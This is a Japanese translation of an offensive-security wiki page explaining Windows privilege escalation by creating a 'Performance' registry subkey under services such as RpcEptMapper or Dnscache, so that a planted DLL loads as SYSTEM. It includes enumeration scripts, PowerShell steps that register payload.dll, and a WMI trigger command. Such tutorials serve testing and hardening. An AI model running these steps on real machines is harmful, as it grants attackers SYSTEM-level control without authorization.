# <span class="translation-source-anchor" id="appenddataaddsubdirectory-permission-over-service-registry"></span>サービスレジストリに対するAppendData/AddSubdirectory権限

{{#include ../../banners/hacktricks-training.md}}

**元の投稿はこちらです** [**https://itm4n.github.io/windows-registry-rpceptmapper-eop/**](https://itm4n.github.io/windows-registry-rpceptmapper-eop/)<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="summary"></span>概要

サービスレジストリキーに対する **`Create Subkey`** / **`AppendData/AddSubdirectory`** の権限しかなくても、権限昇格につながる有力な手がかりになります。通常、既存の値である`ImagePath`、`ServiceDll`などを直接上書きすることは**できません**が、次の場所に **`Performance`** 子キーを作成できる可能性はあります：

- **`HKLM\SYSTEM\CurrentControlSet\Services\RpcEptMapper`**
- **`HKLM\SYSTEM\CurrentControlSet\Services\Dnscache`**
- トークンに **`KEY_CREATE_SUB_KEY`** 権限がある、その他の **`HKLM\SYSTEM\CurrentControlSet\Services\<service>`** キー

ポイントは、Windowsが従来の**PerfLib V1**登録モデルを今もサポートしていることです。サービスに **`Performance`** サブキーがあると、パフォーマンスカウンターの利用側がデータを要求した際に、WindowsはそこからDLLを読み込むことがあります。

Microsoftのドキュメントによると、最小限の登録内容は次のとおりです。<sup>[[1]](#references)</sup>

```text
HKLM\SYSTEM\CurrentControlSet\Services\<service>\Performance
  Library = C:\Path\payload.dll
  Open    = OpenPerfData
  Collect = CollectPerfData
  Close   = ClosePerfData
```

したがって、攻撃者側の要点は次のとおりです。**`CreateSubKey`ではなく`SetValue`の権限しか得られていないという理由だけで、サービスレジストリに関する発見を見逃さないでください**。<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="why-this-is-enough-for-code-execution"></span>これでコード実行が可能になる理由

これらのサービスでは、`Performance`サブキーは通常デフォルトでは**存在せず**、必要なプリミティブは **`KEY_CREATE_SUB_KEY`** です。キーが作成され、`Library`/`Open`/`Collect`/`Close`が含まれると、**パフォーマンスカウンターの利用側**がDLLの読み込みを引き起こせます。<sup>[[3]](#references)</sup>

重要な点をいくつか挙げます。

- **`Library`** 値には、**DLLのフルパス**を指定できます。
- DLLは **`OpenPerfData`**、**`CollectPerfData`**、**`ClosePerfData`** をエクスポートし、`ERROR_SUCCESS`を返す必要があります。
- コードは**利用側のコンテキスト**で実行され、**必ずしも脆弱なサービスプロセス自体で実行されるわけではありません**。
- 典型的な`RpcEptMapper` / `Dnscache`のケースでは、**WMIパフォーマンスクエリ**によって **`wmiprvse.exe`** が **`NT AUTHORITY\SYSTEM`** としてDLLを読み込むことがあります。

このため、トリアージ時にこの手口を見落としやすいのです。親サービスキーは「完全な書き込み可能」ではありませんが、それでも悪用可能です。

## <span class="translation-source-anchor" id="quick-enumeration"></span>簡単な列挙方法

**AccessChk**を使った手動の確認：

```bash
accesschk.exe -k -w hklm\system\currentcontrolset\services\rpceptmapper
accesschk.exe -k -w hklm\system\currentcontrolset\services\dnscache
```

サービスキーに対する **`CreateSubKey`** 権限を持つ低権限のプリンシパルを探すPowerShellの例：

```powershell
Get-ChildItem HKLM:\SYSTEM\CurrentControlSet\Services | ForEach-Object {
  $weak = (Get-Acl $_.PSPath).Access | Where-Object {
    $_.AccessControlType -eq 'Allow' -and
    ($_.RegistryRights -band [System.Security.AccessControl.RegistryRights]::CreateSubKey) -eq [System.Security.AccessControl.RegistryRights]::CreateSubKey -and
    $_.IdentityReference -match 'Users|Authenticated Users|INTERACTIVE|Network Configuration Operators'
  }
  if ($weak) {
    [pscustomobject]@{Service=$_.PSChildName; Principals=($weak.IdentityReference -join ', '); Rights=($weak.RegistryRights -join '; ')}
  }
}
```

便利なツール：

- **PrivescCheck**：`Get-ModifiableRegistryPath`は、この種の問題を見つけるために作られました。<sup>[[3]](#references)</sup>
- **SharpUp**：`SharpUp.exe audit ModifiableServiceRegistryKeys`
- **Perfusion**：DLL のドロップ、`Performance` の登録、WMI トリガー、トークンの複製、旧式の脆弱なターゲットでのクリーンアップを自動化します（例：`Perfusion.exe -c cmd -i -k Dnscache`）。<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="abuse-flow"></span>悪用の手順

`Performance` サブキーを作成し、必要な値を設定します。<sup>[[3]](#references)</sup>

```powershell
$svc = 'RpcEptMapper' # or Dnscache / NetBT / another vulnerable service
$k = "HKLM:\SYSTEM\CurrentControlSet\Services\$svc\Performance"
New-Item $k -Force | Out-Null
New-ItemProperty $k -Name Library -Value "$pwd\payload.dll" -PropertyType String -Force | Out-Null
New-ItemProperty $k -Name Open -Value 'OpenPerfData' -PropertyType String -Force | Out-Null
New-ItemProperty $k -Name Collect -Value 'CollectPerfData' -PropertyType String -Force | Out-Null
New-ItemProperty $k -Name Close -Value 'ClosePerfData' -PropertyType String -Force | Out-Null
```

次に、**特権**パフォーマンスコンシューマーをトリガーします。典型的な例は、`Win32_Perf*` クラスに対する WMI クエリです。<sup>[[3]](#references)</sup>

```powershell
powershell.exe -NoProfile -Command "Get-WmiObject -List | Where-Object { $_.Name -like 'Win32_Perf*' } | Out-Null"
```

運用上の注意:

- **`perfmon.exe`** を起動すると、カウンター登録が正しいことを確認できますが、通常は DLL が**自分自身のユーザーコンテキスト**で読み込まれるだけです。
- 実際に LPE を行うには、**WMI** などの**特権**コンシューマーをトリガーします。
- 独自のエクスプロイトを作成する場合、DLL 内から直接 `cmd.exe` を起動すると、通常は**セッション 0**のシェルが起動します。`Perfusion` は、攻撃者のセッションで中断状態として作成されたプロセスに特権トークンを複製することで、この問題を解決します。<sup>[[4]](#references)</sup>
- DLL のアーキテクチャをターゲットのコンシューマーに合わせます（**x64 システムでは x64**）。

## <span class="translation-source-anchor" id="version-notes--recent-developments"></span>バージョンに関する注記／最近の動向

以前から、標準で存在する弱いキーは次のとおりです。<sup>[[4]](#references)</sup>

- **Windows 7 / Windows Server 2008 R2**：`RpcEptMapper` と `Dnscache`
- **Windows 8 / Windows Server 2012**：`RpcEptMapper`

`Perfusion` によると、**2021 年 4 月**の更新プログラムにより、更新済みの **Windows 8 / Windows Server 2012** では容易に悪用できる経路が塞がれました。一方、**Windows 7 / Windows Server 2008 R2** は **`Dnscache`** を介して引き続き悪用可能でした。<sup>[[4]](#references)</sup>

この手法は**過去のものに限りません**。**2025 年 1 月**、Microsoft は、**`Network Configuration Operators`** のメンバーが **`Dnscache`** および **`NetBT`** の下にサブキーを作成できる、関連する AD DS の問題に対処しました。同じ**パフォーマンスカウンター DLL 登録**の手法を再利用して、サポート対象システムで **SYSTEM** 権限を取得することもできました。<sup>[[2]](#references)</sup>

したがって、現在における一般的な教訓は次のとおりです。低権限のプリンシパルが **`CreateSubKey`** を **`HKLM\SYSTEM\CurrentControlSet\Services\<service>`** に対して持つ場合、この指摘を却下する前に、**`Performance`** 子キーだけで十分かどうかを確認してください。

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Microsoft Learn - アプリケーションのパフォーマンスキーの作成](https://learn.microsoft.com/en-us/windows/win32/perfctrs/creating-the-applications-performance-key)
- [2] [BirkeP - Active Directory ドメイン サービスの権限昇格の脆弱性（CVE-2025-21293）](https://birkep.github.io/posts/Windows-LPE/)
- [3] [itm4n - Windows RpcEptMapper サービスのレジストリ権限の不備による権限昇格](https://itm4n.github.io/windows-registry-rpceptmapper-eop/)
- [4] [itm4n - Perfusion（RpcEptMapper レジストリキーのアクセス許可の脆弱性を悪用するエクスプロイト）](https://github.com/itm4n/Perfusion)

{{#include ../../banners/hacktricks-training.md}}
